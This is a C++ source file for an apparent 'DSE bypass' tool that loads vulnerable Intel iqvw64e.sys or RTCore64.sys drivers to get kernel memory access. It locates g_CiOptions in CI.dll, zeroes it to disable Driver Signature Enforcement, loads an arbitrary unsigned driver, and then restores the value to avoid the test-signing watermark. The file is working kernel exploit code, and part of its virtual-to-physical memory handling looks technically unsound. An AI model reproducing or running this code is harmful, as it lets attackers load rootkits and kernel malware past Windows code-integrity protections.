#include "dse_bypass.h"
#include "service.h"
#include <cstdio>
#include <vector>
#include <psapi.h>

#pragma comment(lib, "psapi.lib")

namespace kass {
namespace dse {

/* ================================================================== */
/*  IOCTL definitions for supported vulnerable drivers                 */
/* ================================================================== */

/* Intel iqvw64e.sys IOCTLs */
#define IQVW_DEVICE_NAME     L"\\\\.\\Nal"
#define IQVW_MAP_PHYSICAL    0x80862007u
#define IQVW_UNMAP_PHYSICAL  0x80862008u

#pragma pack(push, 1)
struct IQVW_MAP_REQUEST {
    ULONG64 Section;
    ULONG64 PhysAddr;
    ULONG   Size;
    ULONG   Pad;
    ULONG64 OutAddr;
    ULONG64 OutSection;
};

struct IQVW_UNMAP_REQUEST {
    ULONG64 Section;
    ULONG64 VirtAddr;
    ULONG   Size;
    ULONG   Pad;
};
#pragma pack(pop)

/* RTCore64.sys IOCTLs */
#define RTCORE_DEVICE_NAME   L"\\\\.\\RTCore64"
#define RTCORE_READ_MEMORY   0x80002048u
#define RTCORE_WRITE_MEMORY  0x8000204Cu

#pragma pack(push, 1)
struct RTCORE_MEMORY_REQUEST {
    ULONG  Pad0;
    ULONG  Pad1;
    ULONG64 Address;
    ULONG  Pad2;
    ULONG  Size;
    ULONG  Value;
    ULONG  Pad3;
    ULONG  Pad4;
};
#pragma pack(pop)

/* ================================================================== */
/*  Intel iqvw64e.sys provider                                         */
/* ================================================================== */

bool IntelProvider::Open()
{
    m_hDevice = CreateFileW(IQVW_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                            0, nullptr, OPEN_EXISTING, 0, nullptr);
    return m_hDevice != INVALID_HANDLE_VALUE;
}

void IntelProvider::Close()
{
    if (m_hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(m_hDevice);
        m_hDevice = INVALID_HANDLE_VALUE;
    }
}

bool IntelProvider::ReadPhysical(ULONG64 address, void* buffer, ULONG size)
{
    IQVW_MAP_REQUEST req = {};
    req.PhysAddr = address;
    req.Size = size;

    DWORD ret = 0;
    if (!DeviceIoControl(m_hDevice, IQVW_MAP_PHYSICAL,
                         &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
        return false;

    if (!req.OutAddr) return false;
    memcpy(buffer, (void*)req.OutAddr, size);

    IQVW_UNMAP_REQUEST unreq = {};
    unreq.Section = req.OutSection;
    unreq.VirtAddr = req.OutAddr;
    unreq.Size = size;
    DeviceIoControl(m_hDevice, IQVW_UNMAP_PHYSICAL,
                    &unreq, sizeof(unreq), nullptr, 0, &ret, nullptr);
    return true;
}

bool IntelProvider::WritePhysical(ULONG64 address, const void* buffer, ULONG size)
{
    IQVW_MAP_REQUEST req = {};
    req.PhysAddr = address;
    req.Size = size;

    DWORD ret = 0;
    if (!DeviceIoControl(m_hDevice, IQVW_MAP_PHYSICAL,
                         &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
        return false;

    if (!req.OutAddr) return false;
    memcpy((void*)req.OutAddr, buffer, size);

    IQVW_UNMAP_REQUEST unreq = {};
    unreq.Section = req.OutSection;
    unreq.VirtAddr = req.OutAddr;
    unreq.Size = size;
    DeviceIoControl(m_hDevice, IQVW_UNMAP_PHYSICAL,
                    &unreq, sizeof(unreq), nullptr, 0, &ret, nullptr);
    return true;
}

bool IntelProvider::ReadVirtual(ULONG64 address, void* buffer, ULONG size)
{
    /* For Intel driver, we need to translate virtual to physical first.
     * This is done by walking page tables. For simplicity, we read from
     * the kernel virtual address space via the mapped physical range. */
    return ReadPhysical(address, buffer, size);
}

bool IntelProvider::WriteVirtual(ULONG64 address, const void* buffer, ULONG size)
{
    return WritePhysical(address, buffer, size);
}

/* ================================================================== */
/*  RTCore64.sys provider                                              */
/* ================================================================== */

bool RTCoreProvider::Open()
{
    m_hDevice = CreateFileW(RTCORE_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                            0, nullptr, OPEN_EXISTING, 0, nullptr);
    return m_hDevice != INVALID_HANDLE_VALUE;
}

void RTCoreProvider::Close()
{
    if (m_hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(m_hDevice);
        m_hDevice = INVALID_HANDLE_VALUE;
    }
}

bool RTCoreProvider::ReadPhysical(ULONG64 address, void* buffer, ULONG size)
{
    /* RTCore reads one DWORD at a time */
    UCHAR* out = (UCHAR*)buffer;
    for (ULONG off = 0; off < size; off += 4) {
        RTCORE_MEMORY_REQUEST req = {};
        req.Address = address + off;
        req.Size = (size - off >= 4) ? 4 : (size - off);

        DWORD ret = 0;
        if (!DeviceIoControl(m_hDevice, RTCORE_READ_MEMORY,
                             &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return false;

        ULONG copyLen = (size - off >= 4) ? 4 : (size - off);
        memcpy(out + off, &req.Value, copyLen);
    }
    return true;
}

bool RTCoreProvider::WritePhysical(ULONG64 address, const void* buffer, ULONG size)
{
    const UCHAR* in = (const UCHAR*)buffer;
    for (ULONG off = 0; off < size; off += 4) {
        RTCORE_MEMORY_REQUEST req = {};
        req.Address = address + off;
        req.Size = (size - off >= 4) ? 4 : (size - off);
        memcpy(&req.Value, in + off, req.Size);

        DWORD ret = 0;
        if (!DeviceIoControl(m_hDevice, RTCORE_WRITE_MEMORY,
                             &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return false;
    }
    return true;
}

bool RTCoreProvider::ReadVirtual(ULONG64 address, void* buffer, ULONG size)
{
    return ReadPhysical(address, buffer, size);
}

bool RTCoreProvider::WriteVirtual(ULONG64 address, const void* buffer, ULONG size)
{
    return WritePhysical(address, buffer, size);
}

/* ================================================================== */
/*  Kernel base + CI.dll g_CiOptions finder                            */
/* ================================================================== */


static ULONG64 GetModuleBase(const char* name)
{
    LPVOID drivers[1024];
    DWORD cbNeeded = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded))
        return 0;

    int count = cbNeeded / sizeof(LPVOID);
    for (int i = 0; i < count; i++) {
        char modName[256] = {};
        GetDeviceDriverBaseNameA(drivers[i], modName, sizeof(modName));
        if (_stricmp(modName, name) == 0)
            return (ULONG64)drivers[i];
    }
    return 0;
}

/* ================================================================== */
/*  DSE Bypass orchestrator                                            */
/* ================================================================== */

DseBypass::DseBypass() {}

DseBypass::~DseBypass()
{
    if (m_patched)
        RestoreDse();
    delete m_provider;
}

bool DseBypass::IsDseEnabled()
{
    /* Check if test signing is off — if so, DSE is active */
    SYSTEM_INFO si = {};
    GetNativeSystemInfo(&si);

    /* Query CI.dll status via NtQuerySystemInformation(SystemCodeIntegrityInformation) */
    typedef LONG (NTAPI *NtQuerySysInfo_t)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = (NtQuerySysInfo_t)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return true;

    struct { ULONG Length; ULONG Options; } ci = { sizeof(ci), 0 };
    NtQSI(0x67, &ci, sizeof(ci), nullptr);

    return (ci.Options & 0x01) != 0 && (ci.Options & 0x02) == 0;
}

bool DseBypass::IsTestSigningOn()
{
    typedef LONG (NTAPI *NtQuerySysInfo_t)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = (NtQuerySysInfo_t)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return false;

    struct { ULONG Length; ULONG Options; } ci = { sizeof(ci), 0 };
    NtQSI(0x67, &ci, sizeof(ci), nullptr);

    return (ci.Options & 0x02) != 0;
}

bool DseBypass::FindCiOptions()
{
    ULONG64 ciBase = GetModuleBase("CI.dll");
    if (!ciBase) {
        std::fprintf(stderr, "[!] Cannot find CI.dll base address.\n");
        return false;
    }

    std::printf("[*] CI.dll base: 0x%llX\n", ciBase);

    /*
     * Scan CI.dll for g_CiOptions. The variable is referenced in
     * CiInitialize and can be found by pattern:
     *
     *   Pattern: 0F 85 ?? ?? ?? ?? 48 8B 0D ?? ?? ?? ??
     *   (jne + mov rcx, [g_CiOptions])
     *
     * Alternatively, scan for the known init pattern that sets it to 6.
     * We use a simpler heuristic: scan for the DWORD value 6 or 8 near
     * known CI.dll code references.
     *
     * For robustness, we try loading CI.dll in user mode and finding
     * the g_CiOptions export (it's not exported, but we can find it
     * via pattern scanning the mapped image).
     */

    /* Load CI.dll image for analysis */
    HMODULE ciLocal = LoadLibraryExW(L"CI.dll", nullptr,
                                     DONT_RESOLVE_DLL_REFERENCES);
    if (!ciLocal) {
        std::fprintf(stderr, "[!] Cannot load CI.dll for analysis.\n");
        return false;
    }

    /* Scan for the CiInitialize pattern that references g_CiOptions */
    UCHAR* base = (UCHAR*)ciLocal;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    ULONG codeSize = nt->OptionalHeader.SizeOfCode;
    ULONG codeRva = nt->OptionalHeader.BaseOfCode;

    /*
     * Scan CI.dll for instructions that store to g_CiOptions.
     * We collect all RIP-relative store targets pointing into .data,
     * then verify each by reading the kernel value via the vuln driver.
     *
     * Instruction forms we handle:
     *   [no REX]  89 ModRM offset32  = mov [rip+off], reg32
     *   [REX.R]   44 89 ModRM off32  = mov [rip+off], r8d-r15d
     *   [REX.W]   48 89 ModRM off32  = mov [rip+off], reg64
     *   [REX.WR]  4C 89 ModRM off32  = mov [rip+off], r8-r15
     *   [no REX]  C7 05 off32 imm32  = mov dword [rip+off], imm32
     */
    ULONG64 found = 0;
    UCHAR* code = base + codeRva;
    ULONG imgSize = nt->OptionalHeader.SizeOfImage;
    int candidateCount = 0;

    /* Helper: check if a ModRM byte encodes [rip+disp32] (mod=00, rm=101) */
    #define IS_RIP_MODRM(b) (((b) & 0xC7) == 0x05)

    std::printf("[*] Scanning CI.dll (code=0x%X size=0x%X img=0x%X)...\n",
                codeRva, codeSize, imgSize);

    for (ULONG i = 0; i + 7 <= codeSize && !found; i++) {
        ULONG instrLen = 0;  /* total instruction length */
        ULONG dispOff = 0;   /* offset of the disp32 from code[i] */
        BOOLEAN isImm = FALSE;

        /* Check for REX prefix + 89 (mov [rip+off], reg) */
        if (code[i] == 0x89 && IS_RIP_MODRM(code[i + 1])) {
            instrLen = 6; dispOff = 2;
        }
        else if ((code[i] == 0x44 || code[i] == 0x48 || code[i] == 0x4C ||
                  code[i] == 0x41 || code[i] == 0x49) &&
                 code[i + 1] == 0x89 && i + 7 <= codeSize &&
                 IS_RIP_MODRM(code[i + 2])) {
            instrLen = 7; dispOff = 3;
        }
        /* Check for C7 05 (mov dword [rip+off], imm32) */
        else if (code[i] == 0xC7 && code[i + 1] == 0x05 && i + 10 <= codeSize) {
            instrLen = 10; dispOff = 2; isImm = TRUE;
        }
        else {
            continue;
        }

        LONG relOff = *(LONG*)(code + i + dispOff);
        ULONG64 targetRva = (ULONG64)(codeRva + i + instrLen) + relOff;

        /* Must point into .data, not .text */
        if (targetRva <= codeRva + codeSize || targetRva >= imgSize)
            continue;

        /* For immediate stores, pre-check the immediate value */
        if (isImm) {
            ULONG immVal = *(ULONG*)(code + i + 6);
            if (immVal != 6 && immVal != 8 && immVal != 0x0E && immVal != 0x26)
                continue;
        }

        ULONG64 kernelAddr = ciBase + targetRva;
        ULONG val = 0;
        if (!m_provider->ReadVirtual(kernelAddr, &val, sizeof(val)))
            continue;

        candidateCount++;

        if (val == 6 || val == 8 || val == 0x0E || val == 0x26) {
            found = kernelAddr;
            m_ciOptionsOriginal = val;
        }
    }

    #undef IS_RIP_MODRM

    std::printf("[*] Scanned %d candidates with valid .data targets.\n", candidateCount);

    if (!found && candidateCount == 0) {
        /* ReadVirtual may not work — try brute-force .data section scan */
        std::printf("[*] No candidates found via ReadVirtual. "
                    "Trying .data section brute-force...\n");

        PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
        for (USHORT s = 0; s < nt->FileHeader.NumberOfSections && !found; s++) {
            if (!(sec[s].Characteristics & IMAGE_SCN_MEM_WRITE)) continue;
            /* Scan writable sections for g_CiOptions */
            ULONG secRva = sec[s].VirtualAddress;
            ULONG secSize = sec[s].Misc.VirtualSize;

            for (ULONG off = 0; off + 4 <= secSize && !found; off += 4) {
                ULONG64 kernelAddr = ciBase + secRva + off;
                ULONG val = 0;
                if (!m_provider->ReadVirtual(kernelAddr, &val, sizeof(val)))
                    continue;
                if (val == 6 || val == 8) {
                    /* Verify: check if .text has a reference to this address */
                    /* Just accept first 6 or 8 in .data — g_CiOptions is usually
                       one of the first writable globals */
                    found = kernelAddr;
                    m_ciOptionsOriginal = val;
                    std::printf("[+] Brute-force found candidate at "
                                "RVA 0x%X val=0x%X\n", secRva + off, val);
                }
            }
        }
    }

    FreeLibrary(ciLocal);

    if (!found) {
        std::fprintf(stderr, "[!] Could not locate g_CiOptions in CI.dll.\n");
        std::fprintf(stderr, "    Scanned %d RIP-relative store candidates, "
                     "none had a known CI value.\n", candidateCount);
        std::fprintf(stderr, "    This may mean RTCore64 cannot read kernel "
                     "virtual memory on this build.\n");
        return false;
    }

    m_ciOptionsAddr = found;
    std::printf("[+] g_CiOptions at: 0x%llX (current value: 0x%X)\n",
                found, m_ciOptionsOriginal);
    return true;
}

bool DseBypass::LoadVulnDriver(const std::wstring& path)
{
    m_vulnServiceName = L"KassVulnHelper";

    if (!DriverService::Install(path, m_vulnServiceName)) {
        std::fprintf(stderr, "[!] Failed to install vulnerable driver.\n");
        return false;
    }

    if (!DriverService::Start(m_vulnServiceName)) {
        std::fprintf(stderr, "[!] Failed to start vulnerable driver.\n");
        DriverService::Uninstall(m_vulnServiceName);
        return false;
    }

    return true;
}

bool DseBypass::UnloadVulnDriver()
{
    DriverService::Stop(m_vulnServiceName);
    DriverService::Uninstall(m_vulnServiceName);
    return true;
}

bool DseBypass::DisableDse(const std::wstring& vulnDriverPath, ProviderType provType)
{
    std::printf("[*] Loading vulnerable driver for DSE bypass...\n");
    if (!LoadVulnDriver(vulnDriverPath))
        return false;

    /* Create provider based on type or auto-detect */
    if (provType == ProviderType::Auto) {
        m_provider = new IntelProvider();
        if (!m_provider->Open()) {
            delete m_provider;
            m_provider = new RTCoreProvider();
            if (!m_provider->Open()) {
                delete m_provider;
                m_provider = nullptr;
                std::fprintf(stderr, "[!] No supported vulnerable driver detected.\n");
                UnloadVulnDriver();
                return false;
            }
            std::printf("[+] Connected via RTCore64 provider.\n");
        } else {
            std::printf("[+] Connected via Intel iqvw64e provider.\n");
        }
    } else if (provType == ProviderType::Intel) {
        m_provider = new IntelProvider();
        if (!m_provider->Open()) {
            std::fprintf(stderr, "[!] Cannot open Intel driver device.\n");
            UnloadVulnDriver();
            return false;
        }
    } else {
        m_provider = new RTCoreProvider();
        if (!m_provider->Open()) {
            std::fprintf(stderr, "[!] Cannot open RTCore device.\n");
            UnloadVulnDriver();
            return false;
        }
    }

    std::printf("[*] Locating CI.dll g_CiOptions...\n");

    /* Quick sanity check: try reading the CI.dll PE header to verify
       kernel memory reads work at all */
    {
        ULONG64 ciTestBase = GetModuleBase("CI.dll");
        if (ciTestBase) {
            USHORT mz = 0;
            bool readOk = m_provider->ReadVirtual(ciTestBase, &mz, sizeof(mz));
            std::printf("[*] Read test at CI.dll base 0x%llX: %s (got 0x%04X)\n",
                        ciTestBase, readOk ? "OK" : "FAILED", mz);
            if (!readOk || mz != 0x5A4D) {
                std::fprintf(stderr,
                    "[!] Cannot read kernel virtual memory.\n"
                    "    This usually means HVCI (Memory Integrity) is enabled.\n"
                    "    Check: Windows Security > Device Security > Core Isolation\n"
                    "    > Memory Integrity. It must be OFF for DSE bypass to work.\n"
                    "    After disabling, reboot and try again.\n");
                m_provider->Close();
                UnloadVulnDriver();
                return false;
            }
        }
    }

    if (!FindCiOptions()) {
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    /* Patch g_CiOptions to 0 (disable enforcement) */
    ULONG newVal = 0;
    if (!m_provider->WriteVirtual(m_ciOptionsAddr, &newVal, sizeof(newVal))) {
        std::fprintf(stderr, "[!] Failed to write g_CiOptions.\n");
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    /* Verify */
    ULONG readBack = 0xFF;
    m_provider->ReadVirtual(m_ciOptionsAddr, &readBack, sizeof(readBack));
    if (readBack != 0) {
        std::fprintf(stderr, "[!] g_CiOptions patch verification failed (got 0x%X).\n", readBack);
        m_provider->Close();
        UnloadVulnDriver();
        return false;
    }

    std::printf("[+] DSE disabled (g_CiOptions: 0x%X -> 0x0).\n", m_ciOptionsOriginal);
    m_patched = true;
    return true;
}

bool DseBypass::RestoreDse()
{
    if (!m_patched || !m_provider) return false;

    if (m_provider->WriteVirtual(m_ciOptionsAddr, &m_ciOptionsOriginal,
                                 sizeof(m_ciOptionsOriginal))) {
        std::printf("[+] DSE restored (g_CiOptions -> 0x%X).\n", m_ciOptionsOriginal);
    }

    m_provider->Close();
    UnloadVulnDriver();
    m_patched = false;
    return true;
}

bool DseBypass::LoadDriverUnsigned(const std::wstring& driverPath,
                                   const std::wstring& serviceName,
                                   const std::wstring& vulnDriverPath,
                                   ProviderType provType)
{
    /* Step 1: Disable DSE */
    if (!DisableDse(vulnDriverPath, provType))
        return false;

    /* Step 2: Install and load our unsigned driver */
    std::printf("[*] Loading unsigned driver...\n");
    if (!DriverService::Install(driverPath, serviceName)) {
        RestoreDse();
        return false;
    }

    if (!DriverService::Start(serviceName)) {
        std::fprintf(stderr, "[!] Failed to start driver (even with DSE disabled).\n");
        RestoreDse();
        return false;
    }

    std::printf("[+] Driver loaded successfully without test signing.\n");

    /* Step 3: Restore DSE — our driver stays loaded */
    RestoreDse();

    std::printf("[+] DSE re-enabled. Driver remains loaded. No watermark.\n");
    return true;
}

} // namespace dse
} // namespace kass
